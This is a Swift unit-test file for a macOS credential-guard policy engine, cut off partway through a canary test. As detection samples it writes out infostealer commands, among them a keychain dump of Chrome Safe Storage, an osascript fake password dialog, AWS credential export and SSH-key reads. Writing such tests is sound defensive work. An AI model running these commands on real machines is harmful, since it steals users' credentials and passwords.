import Foundation
import XCTest
@testable import ThieftBlock

final class PolicyEngineTests: XCTestCase {
    private let engine = PolicyEngine()
    private let home = "/Users/tester"
    private var vaults: [ProtectedVault]!

    override func setUp() {
        super.setUp()
        vaults = VaultCatalog.defaultVaults()
        vaults.append(CredentialHardener.makeCanaryVault(homeDirectory: home))
    }

    func testOnlyExplicitServiceSelectsKeychainVault() throws {
        let idx = try XCTUnwrap(vaults.firstIndex { $0.id == "browser.chrome" })
        vaults[idx].mode = .watchOnly
        for args in [["security", "-i", "-p", "Chrome"], ["security", "find-generic-password", "-wa", "Chrome"],
                     ["security", "find-generic-password", "-s", "Other", "-s", "Chrome", "-w"]] {
            let actor = ProcessInfoRecord(pid: 100, executablePath: "/usr/bin/security", processName: "security", arguments: args)
            let decision = engine.evaluateCommandLineThreat(actor: actor, vaults: vaults, rules: [])
            XCTAssertEqual(decision?.vault.id, "pm.keychain")
            XCTAssertEqual(decision?.verdict, .held)
        }
    }

    func testSharingMaintenanceRequiresDirectOpenAndVerifiedIdentity() {
        let actor = ProcessInfoRecord(pid: 1262, ppid: 1, executablePath: "/usr/libexec/sharingd", processName: "sharingd",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true, bundleID: "com.apple.sharingd"))
        let root = home + "/Library/Keychains/"
        let lock = root + ".fl34AC2A0A"
        func verdict(_ process: ProcessInfoRecord, _ path: String, layer: String = "VNode/libproc",
                     rules: [TrustRule] = []) -> AccessVerdict? {
            engine.evaluateFileAccess(actor: process, touchedPath: path, operation: "open file observed",
                                      detectionLayer: layer, vaults: vaults, rules: rules, homeDirectory: home)?.verdict
        }
        XCTAssertEqual(verdict(actor, lock), .allowed)
        XCTAssertEqual(verdict(actor, root + "login.keychain-db.sb-49edacb7-HPILCH"), .allowed)
        for path in [root + "login.keychain-db", root + "sub/.fl34AC2A0A", lock + ".bak",
                     root + "login.keychain-db.sb-49edacb7-HPILC/", "/Library/Keychains/.fl34AC2A0A",
                     home + "/.ssh/id_rsa"] {
            XCTAssertEqual(verdict(actor, path), .held, path)
        }
        XCTAssertEqual(verdict(actor, lock, layer: "CLI Guard"), .held)
        let deny = TrustRule(executablePath: actor.executablePath, processName: "sharingd", vaultID: "pm.keychain", action: .deny)
        XCTAssertEqual(verdict(actor, lock, rules: [deny]), .stopped)
        let changes: [(inout ProcessInfoRecord) -> Void] = [
            { $0.ppid = 42 }, { $0.uid += 1 }, { $0.executablePath = "/tmp/sharingd" },
            { $0.codeSignature.isValid = false }, { $0.codeSignature.bundleID = "com.apple.other" },
            { $0.codeSignature.isApplePlatformBinary = false }, { $0.codeSignature.isAdHoc = true },
            { $0.suspiciousFlags = ["DYLD_INSERT_LIBRARIES"] }
        ]
        for change in changes {
            var other = actor
            change(&other)
            XCTAssertNotEqual(verdict(other, lock), .allowed)
        }
    }

    func testSafariPlatformHelperOnlyOwnsDirectLoginKeychainOpens() {
        let id = "com.apple.SafariPlatformSupport.Helper"
        let path = "/System/Library/PrivateFrameworks/SafariPlatformSupport.framework/Versions/A/"
            + "XPCServices/\(id).xpc/Contents/MacOS/\(id)"
        let login = home + "/Library/Keychains/login.keychain-db"
        let helper = ProcessInfoRecord(pid: 74855, ppid: 1,
            executablePath: "/System/Volumes/Preboot/Cryptexes/OS" + path, processName: id,
            arguments: [path], codeSignature: CodeSignatureSummary(
                isSigned: true, isValid: true, isApplePlatformBinary: true, bundleID: id))
        func decision(_ actor: ProcessInfoRecord, _ file: String, layer: String = "VNode/libproc",
                      operation: String = "open file observed", rules: [TrustRule] = []) -> PolicyDecision? {
            engine.evaluateFileAccess(actor: actor, touchedPath: file, operation: operation,
                                      detectionLayer: layer, vaults: vaults, rules: rules, homeDirectory: home)
        }
        var system = helper
        system.executablePath = path
        for actor in [helper, system] {
            XCTAssertEqual(decision(actor, login)?.verdict, .allowed)
            XCTAssertEqual(decision(actor, login)?.threatKind, .ownerAccess)
            let deny = TrustRule(executablePath: actor.executablePath, processName: id, vaultID: "pm.keychain", action: .deny)
            XCTAssertEqual(decision(actor, login, rules: [deny])?.verdict, .stopped)
        }
        XCTAssertEqual(decision(helper, login, layer: "CLI Guard")?.verdict, .held)
        XCTAssertEqual(decision(helper, login, operation: "reads")?.verdict, .held)
        for file in [login + "-wal", login + " ", login + ".sb-49edacb7-HPILCH",
                     home + "/Library/Keychains/other.keychain-db", "/Library/Keychains/System.keychain"] {
            XCTAssertEqual(decision(helper, file)?.verdict, .held, file)
        }
        let changes: [(inout ProcessInfoRecord) -> Void] = [
            { $0.ppid = 42 }, { $0.uid += 1 }, { $0.executablePath = "/tmp" + path },
            { $0.executablePath = "/Applications/Test.app/Contents/MacOS/" + id },
            { $0.arguments = [] }, { $0.arguments = [path, login] }, { $0.arguments = ["/tmp/" + id] },
            { $0.codeSignature.isValid = false }, { $0.codeSignature.bundleID = "com.apple.Safari" },
            { $0.codeSignature.isApplePlatformBinary = false }, { $0.codeSignature.isAdHoc = true },
            { $0.suspiciousFlags = ["DYLD_INSERT_LIBRARIES"] }
        ]
        for change in changes {
            var other = helper
            change(&other)
            XCTAssertEqual(decision(other, login)?.verdict, .held)
        }
    }

    func testDescriptorNormalizationCannotManufactureAnOwnerException() {
        let temp = home + "/Library/Keychains/login.keychain-db.sb-49edacb7-HPILCH"
        for raw in [temp + "-wal", temp + "-journal", home + "/Library/Keychains/.fl34AC2A0A ",
                    home + "/Library/Keychains/login.keychain-db-wal", home + "/Library/Keychains/login.keychain-db ",
                    home + "/.docker/config.json "] {
            let normalized = FileAccessMonitor.canonicalizeSQLiteSidecar(PolicyEngine.normalizePath(raw, homeDirectory: home))
            XCTAssertNotEqual(normalized, raw)
            XCTAssertEqual(FileAccessMonitor.descriptorPolicyPath(raw: raw, normalized: normalized), raw)
        }
        let db = home + "/Library/Safari/History.db"
        XCTAssertEqual(FileAccessMonitor.descriptorPolicyPath(raw: db + "-wal", normalized: db), db)
    }

    func testAppleKeychainServiceMaintenanceIsBoundToServiceAndFile() {
        let services = [
            ("/System/Library/PrivateFrameworks/TelephonyUtilities.framework/callservicesd", "com.apple.TelephonyUtilities"),
            ("/System/Library/PrivateFrameworks/AssistantServices.framework/Versions/A/Support/assistantd", "com.apple.assistantd")
        ]
        for (path, id) in services {
            var actor = ProcessInfoRecord(pid: 450, ppid: 1, executablePath: path, processName: (path as NSString).lastPathComponent,
                codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true, bundleID: id))
            func verdict(_ file: String, rules: [TrustRule] = []) -> AccessVerdict? {
                engine.evaluateFileAccess(actor: actor, touchedPath: home + "/Library/Keychains/" + file,
                    operation: "open file observed", detectionLayer: "VNode/libproc", vaults: vaults,
                    rules: rules, homeDirectory: home)?.verdict
            }
            let lock = ".fl34AC2A0A"
            XCTAssertEqual(verdict(lock), .allowed)
            XCTAssertEqual(verdict("login.keychain-db.sb-49edacb7-HPILCH"), .allowed)
            XCTAssertEqual(verdict("login.keychain-db"), .held)
            XCTAssertEqual(verdict("nested/" + lock), .held)
            let deny = TrustRule(executablePath: path, processName: actor.processName, vaultID: "pm.keychain", action: .deny)
            XCTAssertEqual(verdict(lock, rules: [deny]), .stopped)
            actor.ppid = 42
            XCTAssertEqual(verdict(lock), .held)
            actor.ppid = 1
            actor.codeSignature.bundleID = "com.apple.sharingd"
            XCTAssertEqual(verdict(lock), .held)
        }
    }

    func testAppleServiceRequiresMatchingIdentityAndVault() {
        let actor = ProcessInfoRecord(pid: 100, ppid: 1, executablePath: "/usr/libexec/networkserviceproxy", processName: "networkserviceproxy",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true, bundleID: "com.apple.other"))
        let decision = engine.evaluateFileAccess(actor: actor, touchedPath: "\(home)/Library/Keychains/login.keychain-db",
                                                vaults: vaults, rules: [], homeDirectory: home)
        XCTAssertEqual(decision?.verdict, .held)
    }

    func testXProtectExceptionRequiresReadOnlyDirectoryAndExactService() {
        let root = "/Library/Apple/System/Library/CoreServices/XProtect.app/Contents/"
        let parent = AncestorProcess(
            pid: 51,
            name: "XProtectPluginService",
            executablePath: root + "XPCServices/XProtectPluginService.xpc/Contents/MacOS/XProtectPluginService",
            startTimeMicroseconds: 1_000_000
        )
        func makeRemediator(_ plugin: String, args: [String]? = nil) -> ProcessInfoRecord {
            let exec = root + "MacOS/XProtectRemediator" + plugin
            return ProcessInfoRecord(
                pid: 52,
                ppid: 51,
                executablePath: exec,
                processName: "XProtectRemediator" + plugin,
                arguments: args ?? [exec, "D45853B4-EA22-47E3-BB32-DC9FBCB62599"],
                ancestry: [parent],
                codeSignature: CodeSignatureSummary(
                    isSigned: true,
                    isValid: true,
                    isApplePlatformBinary: true,
                    bundleID: "com.apple.XProtectFramework.plugins." + plugin
                ),
                startTimeMicroseconds: 1_050_000
            )
        }

        var actor = makeRemediator("Pirrit")
        let profile = home + "/Library/Application Support/Firefox/Profiles/test.default-release"
        func verdict(_ fullPath: String, for candidate: ProcessInfoRecord = actor,
                     operation: String = FileAccessMonitor.directoryOperation,
                     rules: [TrustRule] = []) -> AccessVerdict? {
            engine.evaluateFileAccess(actor: candidate, touchedPath: fullPath, operation: operation,
                                      detectionLayer: "VNode/libproc", vaults: vaults, rules: rules, homeDirectory: home)?.verdict
        }

        // 1. Verified read-only directory inspections across built-in ~/Library app vaults (Firefox, Proton Mail, Chrome, Proton Pass, Safari)
        let allowedLibraryDirs = [
            profile,
            profile + "/weave/logs",
            home + "/Library/Application Support/Proton Mail/Partitions/app/Cache/Cache_Data",
            home + "/Library/Application Support/Google/Chrome/Default/Extensions",
            home + "/Library/Application Support/Proton Pass/Local Storage",
            home + "/Library/Cookies"
        ]
        for dir in allowedLibraryDirs {
            XCTAssertEqual(verdict(dir), .allowed, "Expected verified XProtect read-only dir scan allowed for \(dir)")
            // Direct regular file opens (`open file observed`) on the exact same paths MUST remain held!
            XCTAssertEqual(verdict(dir, operation: "open file observed"), .held, "File content open must remain held for \(dir)")
        }

        // Other official Apple XProtectRemediator* plugins (Adload, KeySteal, MRTv3) follow the same 1-to-1 plugin identity rule
        for plugin in ["Adload", "KeySteal", "MRTv3"] {
            let remediator = makeRemediator(plugin)
            XCTAssertEqual(
                verdict(home + "/Library/Application Support/Proton Mail/Partitions/app/Cache/Cache_Data", for: remediator),
                .allowed
            )
        }

        // 2. Credential file paths and non-~/Library vaults (SSH, AWS, Canary) remain held even if directoryOperation is passed
        for file in ["/logins.json", "/cookies.sqlite", "/key4.db", "/Login Data", "/Cookies.binarycookies"] {
            XCTAssertEqual(verdict(profile + file), .held, file)
            XCTAssertEqual(verdict(profile + file, operation: "open file observed"), .held, file)
        }
        XCTAssertEqual(verdict(home + "/.ssh"), .held)
        XCTAssertEqual(verdict(home + "/.aws"), .held)
        XCTAssertEqual(verdict(home + "/.thieftblock-canary"), .held)

        // 3. Explicit user Deny rule still overrides
        let deny = TrustRule(executablePath: actor.executablePath, processName: actor.processName, vaultID: "browser.firefox", action: .deny)
        XCTAssertEqual(verdict(profile, rules: [deny]), .stopped)

        // 4. Anti-spoofing / LOLBin / CWE-345 checks: injection flags, mismatched plugin bundleID, non-UUID path argv, wrong ppid, PID-wrap timestamp, non-platform sig
        var mismatchedBundle = actor
        mismatchedBundle.codeSignature.bundleID = "com.apple.XProtectFramework.plugins.Adload"
        XCTAssertEqual(verdict(profile, for: mismatchedBundle), .held)

        let pathArgAttempt = makeRemediator("Pirrit", args: [actor.executablePath, profile])
        XCTAssertEqual(verdict(profile, for: pathArgAttempt), .held)

        var recycledParent = actor
        recycledParent.startTimeMicroseconds = 900_000 // older than parent (1_000_000) -> impossible without PID wrap
        XCTAssertEqual(verdict(profile, for: recycledParent), .held)

        actor.suspiciousFlags = ["DYLD_INSERT_LIBRARIES"]
        XCTAssertEqual(verdict(profile), .held)
        actor.suspiciousFlags = []
        actor.ppid = 123
        XCTAssertEqual(verdict(profile), .held)
        actor.ppid = 51
        actor.codeSignature.isApplePlatformBinary = false
        XCTAssertEqual(verdict(profile), .held)
    }

    func testAWSPlaintextRequestsRequireApprovalAcrossDetectionPaths() {
        var actor = ProcessInfoRecord(pid: 444, executablePath: "/usr/local/bin/aws", processName: "aws",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "aws", teamID: "94KV3E626L"))
        let path = home + "/.aws/credentials"
        for args in [["configure", "export-credentials"], ["--profile", "work", "configure", "get", "aws_secret_access_key"],
                     ["configure", "--region=us-east-1", "get", "profile.work.aws_session_token"],
                     ["configure", "get", "--profile", "other", "aws_access_key_id"],
                     ["configure", "export-credentials", "--format", "env"]] {
            actor.arguments = ["aws"] + args
            for (mode, expected) in [(VaultProtectionMode.armedHold, AccessVerdict.held), (.watchOnly, .watched), (.strictStop, .stopped)] {
                XCTAssertEqual(engine.evaluateCommandLineThreat(actor: actor, vaults: vaults, rules: [], globalMode: mode)?.verdict, expected)
                XCTAssertEqual(engine.evaluateFileAccess(actor: actor, touchedPath: path, vaults: vaults, rules: [],
                                                         globalMode: mode, homeDirectory: home)?.verdict, expected)
            }
        }
        let deny = TrustRule(executablePath: actor.executablePath, processName: "aws", vaultID: "shell.aws", action: .deny)
        XCTAssertEqual(engine.evaluateCommandLineThreat(actor: actor, vaults: vaults, rules: [deny])?.verdict, .stopped)
        for args in [["configure"], ["configure", "get", "region"], ["configure", "get", "profile.work.output"],
                     ["--profile", "configure", "s3", "ls"], ["sts", "get-caller-identity"]] {
            actor.arguments = ["aws"] + args
            XCTAssertFalse(PolicyEngine.requestsAWSCredentials(actor.arguments))
            XCTAssertEqual(engine.evaluateFileAccess(actor: actor, touchedPath: path, vaults: vaults, rules: [],
                                                     homeDirectory: home)?.verdict, .allowed)
        }
        XCTAssertNotNil(PolicyEngine.ownerToolTransferReason(processName: "aws",
            arguments: ["aws", "configure", "import", "--csv", "file://" + path], matchedPath: path, homeDirectory: home))
    }

    func testDockerBuildOwnsOnlyVerifiedDirectConfigOpens() {
        let actor = ProcessInfoRecord(pid: 451, executablePath: "/Applications/Docker.app/Contents/MacOS/com.docker.build",
            processName: "com.docker.build", codeSignature: CodeSignatureSummary(
                isSigned: true, isValid: true, bundleID: "com.docker", teamID: "9BNSXJN65R"))
        func verdict(_ process: ProcessInfoRecord, _ file: String = ".docker/config.json",
                     layer: String = "VNode/libproc", rules: [TrustRule] = []) -> AccessVerdict? {
            engine.evaluateFileAccess(actor: process, touchedPath: home + "/" + file, operation: "open file observed",
                                      detectionLayer: layer, vaults: vaults, rules: rules, homeDirectory: home)?.verdict
        }
        XCTAssertEqual(verdict(actor), .allowed)
        XCTAssertEqual(verdict(actor, ".netrc"), .held)
        XCTAssertEqual(verdict(actor, layer: "CLI Guard"), .held)
        let deny = TrustRule(executablePath: actor.executablePath, processName: actor.processName, vaultID: "shell.tokens", action: .deny)
        XCTAssertEqual(verdict(actor, rules: [deny]), .stopped)
        let changes: [(inout ProcessInfoRecord) -> Void] = [
            { $0.codeSignature.teamID = "OTHERTEAM1" }, { $0.codeSignature.bundleID = "com.docker.docker" },
            { $0.codeSignature.isAdHoc = true }, { $0.codeSignature.isValid = false },
            { $0.executablePath = "/tmp/com.docker.build" }, { $0.supplyChainManager = "npm" },
            { $0.suspiciousFlags = ["DYLD_INSERT_LIBRARIES"] }, { $0.uid += 1 }
        ]
        for change in changes {
            var other = actor
            change(&other)
            XCTAssertEqual(verdict(other), .held)
        }
    }

    func testDockerDesktopBackendOwnsOnlyItsConfigWithVerifiedIdentity() {
        var backend = ProcessInfoRecord(
            pid: 89969, executablePath: "/Applications/Docker.app/Contents/MacOS/com.docker.backend",
            processName: "com.docker.backend", arguments: ["com.docker.backend", "services"],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "com.docker.docker", teamID: "9BNSXJN65R")
        )
        func verdict(_ path: String) -> AccessVerdict? {
            engine.evaluateFileAccess(actor: backend, touchedPath: "\(home)/\(path)", vaults: vaults,
                                      rules: [], homeDirectory: home)?.verdict
        }
        XCTAssertEqual(verdict(".docker/config.json"), .allowed)
        XCTAssertEqual(verdict(".npmrc"), .held)
        XCTAssertEqual(verdict(".netrc"), .held)
        backend.codeSignature.teamID = "OTHERTEAM1"
        XCTAssertEqual(verdict(".docker/config.json"), .held)
        backend.codeSignature.teamID = "9BNSXJN65R"
        backend.codeSignature.isValid = false
        XCTAssertEqual(verdict(".docker/config.json"), .held)
        backend.codeSignature.isValid = true
        backend.executablePath = "/tmp/com.docker.backend"
        XCTAssertEqual(verdict(".docker/config.json"), .held)
    }

    func testVaultAliasesMatchAcrossPolicyAndCommandArguments() {
        let snapshots = "/Volumes/com.apple.TimeMachine.localsnapshots"
        let secret = "\(home)/.ssh/id_ed25519"
        let roots = [
            "/System/Volumes/Data",
            "\(snapshots)/snapshot/Data",
            "\(snapshots)/Backups.backupdb/Mac/2026-12-01-120000/Macintosh HD - Data",
            "/System/Volumes/Data\(snapshots)/Backups.backupdb/Mac/2026-12-01-120000/Renamed"
        ]
        for root in roots {
            let path = root + secret
            let actor = ProcessInfoRecord(pid: 123, executablePath: "/bin/cat", processName: "cat", arguments: ["cat", path])
            let decision = engine.evaluateFileAccess(actor: actor, touchedPath: path, vaults: vaults, rules: [], homeDirectory: home)
            XCTAssertEqual(decision?.vault.id, "shell.ssh", path)
            XCTAssertEqual(decision?.verdict, .held, path)
            let matches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
                actor: actor, cwd: home, watchedPrefixes: ["\(home)/.ssh"], homeDirectory: home
            )
            XCTAssertEqual(matches.map(\.matchedPath), [secret], path)
        }
        XCTAssertEqual(engine.matchingVault(forPath: "/System/Volumes/Data/Library/Keychains/System.keychain",
                                             in: vaults, homeDirectory: home)?.id, "pm.keychain")
        for path in ["\(snapshots).copy/snapshot/Data\(secret)", "/Volumes/USB/Data\(secret)",
                     "/System/Volumes/Database\(secret)", "\(snapshots)/snapshot/Data/Users/other/.ssh/id_ed25519"] {
            XCTAssertNil(engine.matchingVault(forPath: path, in: vaults, homeDirectory: home), path)
        }
    }

    func testSnapshotCommandsRespectModeAndIgnoreRoutineBackups() {
        func check(_ arguments: [String], mode: VaultProtectionMode = .armedHold) -> AccessVerdict? {
            let actor = ProcessInfoRecord(pid: 123, executablePath: "/usr/bin/" + arguments[0],
                                          processName: arguments[0], arguments: arguments)
            return engine.evaluateCommandLineThreat(actor: actor, vaults: vaults, rules: [], globalMode: mode)?.verdict
        }
        let mount = ["mount_apfs", "-s", "snapshot", "/dev/disk1s1", "/Volumes/Test"]
        XCTAssertEqual(check(mount), .held)
        XCTAssertEqual(check(mount, mode: .watchOnly), .watched)
        XCTAssertNil(check(mount, mode: .disabled))
        XCTAssertEqual(check(["tmutil", "restore", "/Volumes/com.apple.TimeMachine.localsnapshots/date/Data/Users", "/tmp/out"]), .held)
        XCTAssertNil(check(["tmutil", "listlocalsnapshots", "/"]))
        XCTAssertNil(check(["tmutil", "startbackup"]))
        XCTAssertNil(check(["mount_apfs", "/dev/disk1s1", "/Volumes/Test"]))
    }

    func testPermanentInterpreterGrantsDoNotAuthorizeOtherScripts() throws {
        for name in ["bash", "zsh", "fish", "Python", "python3.15", "python3.13t", "node", "osascript", "perl5.34"] {
            let actor = ProcessInfoRecord(pid: 123, executablePath: "/opt/tools/\(name)", processName: "alias")
            let rule = TrustRule(executablePath: actor.executablePath, processName: actor.processName, action: .allow)
            var restored = try JSONDecoder().decode(TrustRule.self, from: JSONEncoder().encode(rule))
            XCTAssertFalse(restored.matches(actor: actor, targetVaultID: "shell.ssh"), name)
            restored.vaultID = "shell.ssh"
            XCTAssertFalse(restored.matches(actor: actor, targetVaultID: "shell.ssh"), name)
            restored.action = .deny
            XCTAssertTrue(restored.matches(actor: actor, targetVaultID: "shell.ssh"), name)
        }
        let node = ProcessInfoRecord(pid: 124, executablePath: "/opt/bin/node", processName: "node",
                                     codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "app", teamID: "TEAM"))
        var rule = TrustRule(executablePath: "/opt/bin/tool", processName: "tool", bundleID: "app", teamID: "TEAM", action: .allow)
        XCTAssertFalse(rule.matches(actor: node, targetVaultID: "shell.ssh"))
        rule.expiresAt = Date().addingTimeInterval(300)
        XCTAssertTrue(rule.matches(actor: node, targetVaultID: "shell.ssh"))
    }

    func testGenuineSignedBrowserAndPasswordManagerOwnersAreAllowed() {
        let chromeActor = ProcessInfoRecord(
            pid: 2100,
            executablePath: "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
            processName: "Google Chrome",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: false,
                isAdHoc: false,
                bundleID: "com.google.Chrome",
                teamID: "EQHXZ8M8AV"
            )
        )
        let chromeDecision = engine.evaluateFileAccess(
            actor: chromeActor,
            touchedPath: "\(home)/Library/Application Support/Google/Chrome/Default/Login Data",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(chromeDecision?.verdict, .allowed)
        XCTAssertEqual(chromeDecision?.threatKind, .ownerAccess)

        let onePasswordActor = ProcessInfoRecord(
            pid: 2200,
            executablePath: "/Applications/1Password.app/Contents/MacOS/1Password",
            processName: "1Password",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "com.1password.1password",
                teamID: "2BUA8C4S2C"
            )
        )
        let opDecision = engine.evaluateFileAccess(
            actor: onePasswordActor,
            touchedPath: "\(home)/Library/Group Containers/2BUA8C4S2C.com.1password/Library/Application Support/1Password/Data/1password.sqlite",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(opDecision?.verdict, .allowed)

        let protonActor = ProcessInfoRecord(
            pid: 2300,
            executablePath: "/Applications/Proton Pass.app/Contents/MacOS/Proton Pass",
            processName: "Proton Pass",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "me.proton.pass.catalyst",
                teamID: "2SB5Z68H26"
            )
        )
        let protonDecision = engine.evaluateFileAccess(
            actor: protonActor,
            touchedPath: "\(home)/Library/Application Support/Proton Pass/IndexedDB/vault.db",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(protonDecision?.verdict, .allowed)
    }

    func testUnauthorizedProcessReadingBrowserOrPasswordManagerIsHeld() {
        let pythonStealer = ProcessInfoRecord(
            pid: 4412,
            executablePath: "/usr/bin/python3",
            processName: "python3",
            ancestry: [
                AncestorProcess(pid: 900, name: "Terminal", executablePath: "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal"),
                AncestorProcess(pid: 905, name: "zsh", executablePath: "/bin/zsh")
            ],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true, bundleID: "com.apple.python3")
        )

        // Generic Apple-signed interpreter must NOT be allowed to read Safari, Chrome, Firefox, 1Password, Proton Pass, or Keychain!
        let targets = [
            "\(home)/Library/Safari/History.db",
            "\(home)/Library/Application Support/Firefox/Profiles/abc.default-release/logins.json",
            "\(home)/Library/Application Support/Google/Chrome/Default/Login Data",
            "\(home)/Library/Group Containers/2BUA8C4S2C.com.1password/Data/1password.sqlite",
            "\(home)/Library/Application Support/Proton Pass/config.json",
            "\(home)/Library/Keychains/login.keychain-db"
        ]

        for path in targets {
            let decision = engine.evaluateFileAccess(
                actor: pythonStealer,
                touchedPath: path,
                vaults: vaults,
                rules: [],
                globalMode: .armedHold,
                homeDirectory: home
            )
            XCTAssertEqual(decision?.verdict, .held, "Expected python3 to be HELD when touching \(path)")
            XCTAssertEqual(decision?.threatKind, .unauthorizedVaultAccess)
        }
    }

    func testHijackedOrFakeUnsignedVaultAppIsBlockedAsHijacked() {
        let fakeChrome = ProcessInfoRecord(
            pid: 6660,
            executablePath: "/tmp/Google Chrome.app/Contents/MacOS/Google Chrome",
            processName: "Google Chrome",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isAdHoc: true,
                bundleID: "com.google.Chrome",
                teamID: nil
            )
        )

        let decision = engine.evaluateFileAccess(
            actor: fakeChrome,
            touchedPath: "\(home)/Library/Application Support/Google/Chrome/Default/Cookies",
            vaults: vaults,
            rules: [],
            globalMode: .strictStop,
            homeDirectory: home
        )
        XCTAssertEqual(decision?.verdict, .stopped)
        XCTAssertEqual(decision?.threatKind, .hijackedOrTamperedApp)
    }

    func testCodeInjectionAndRemoteDebuggingAbuseOnValidlySignedBrowserIsCaught() {
        let injectedChrome = ProcessInfoRecord(
            pid: 7001,
            executablePath: "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
            processName: "Google Chrome",
            arguments: ["/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", "--remote-debugging-port=9222"],
            suspiciousFlags: ["--remote-debugging-port"],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "com.google.Chrome",
                teamID: "EQHXZ8M8AV"
            )
        )

        let decision = engine.evaluateFileAccess(
            actor: injectedChrome,
            touchedPath: "\(home)/Library/Application Support/Google/Chrome/Default/Login Data",
            vaults: vaults,
            rules: [],
            globalMode: .armedHold,
            homeDirectory: home
        )
        XCTAssertEqual(decision?.verdict, .held)
        XCTAssertEqual(decision?.threatKind, .codeInjectionOrFlagAbuse)
    }

    func testShellCredentialsAllowLegitimateCLIsAndBlockRogueReadersAndSupplyChainScripts() {
        let sshClient = ProcessInfoRecord(
            pid: 3100,
            executablePath: "/usr/bin/ssh",
            processName: "ssh",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true, bundleID: "com.apple.openssh")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: sshClient, touchedPath: "\(home)/.ssh/id_ed25519", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )

        let awsClient = ProcessInfoRecord(
            pid: 3200,
            executablePath: "/opt/homebrew/bin/aws",
            processName: "aws",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "aws", teamID: "94KV3E626L")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: awsClient, touchedPath: "\(home)/.aws/credentials", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )

        // Rogue Developer-ID-signed binary named `aws` or `ssh` in user-writable `/opt/homebrew/bin` MUST NOT get automatic owner trust (CWE-863)
        for (roguePath, rogueName, targetFile) in [
            ("/opt/homebrew/bin/aws", "aws", "\(home)/.aws/credentials"),
            ("/opt/homebrew/bin/ssh", "ssh", "\(home)/.ssh/id_ed25519")
        ] {
            let rogueSignedCLI = ProcessInfoRecord(
                pid: 3201,
                executablePath: roguePath,
                processName: rogueName,
                codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isAdHoc: false, bundleID: rogueName, teamID: "ATTACKER99", cdHash: "deadbeef")
            )
            XCTAssertEqual(
                engine.evaluateFileAccess(actor: rogueSignedCLI, touchedPath: targetFile, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
                .held,
                "Third-party Developer ID binary '\(rogueName)' signed by unrelated team in /opt/homebrew/bin must require explicit approval"
            )
        }

        let azureClient = ProcessInfoRecord(
            pid: 3300,
            executablePath: "/opt/homebrew/bin/az",
            processName: "az",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "az", teamID: "UBF8T346G9")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: azureClient, touchedPath: "\(home)/.azure/msal_token_cache.json", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )

        // Supply-chain attack: `npm install` postinstall script spawning `aws` or `node` reading ~/.aws/credentials
        let poisonedPostinstall = ProcessInfoRecord(
            pid: 3400,
            executablePath: "/opt/homebrew/bin/aws",
            processName: "aws",
            ancestry: [AncestorProcess(pid: 3390, name: "npm", executablePath: "/opt/homebrew/bin/npm")],
            supplyChainManager: "npm"
        )
        let supplyDecision = engine.evaluateFileAccess(
            actor: poisonedPostinstall,
            touchedPath: "\(home)/.aws/credentials",
            vaults: vaults,
            rules: [],
            globalMode: .armedHold,
            homeDirectory: home
        )
        XCTAssertEqual(supplyDecision?.verdict, .held)
        XCTAssertEqual(supplyDecision?.threatKind, .supplyChainScript)
    }

    func testMacOSInfostealerKeychainCLIAndFakePasswordDialogDetection() {
        let chromeKeyStealer = ProcessInfoRecord(
            pid: 8100,
            executablePath: "/usr/bin/security",
            processName: "security",
            arguments: ["security", "find-generic-password", "-w", "-s", "Chrome Safe Storage"]
        )
        let cliDecision = engine.evaluateCommandLineThreat(
            actor: chromeKeyStealer,
            vaults: vaults,
            rules: [],
            globalMode: .armedHold
        )
        XCTAssertEqual(cliDecision?.verdict, .held)
        XCTAssertEqual(cliDecision?.threatKind, .keychainCLIDump)
        XCTAssertEqual(cliDecision?.vault.id, "browser.chrome")

        let amosFakePrompt = ProcessInfoRecord(
            pid: 8200,
            executablePath: "/usr/bin/osascript",
            processName: "osascript",
            arguments: ["osascript", "-e", "display dialog \"macOS Update requires your password\" default answer \"\" with hidden answer"]
        )
        let promptDecision = engine.evaluateCommandLineThreat(
            actor: amosFakePrompt,
            vaults: vaults,
            rules: [],
            globalMode: .strictStop
        )
        XCTAssertEqual(promptDecision?.verdict, .stopped)
        XCTAssertEqual(promptDecision?.threatKind, .fakePasswordPrompt)
    }

    func testCanaryTripwireAndTrustRulesAndExpiration() {
        let curlActor = ProcessInfoRecord(
            pid: 9100,
            executablePath: "/usr/bin/curl",
            processName: "curl"
        )
        let canaryPath = CredentialHardener.canaryCredentialFilePath(homeDirectory: home)

        let canaryHit = engine.evaluateFileAccess(
            actor: curlActor,
            touchedPath: canaryPath,
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
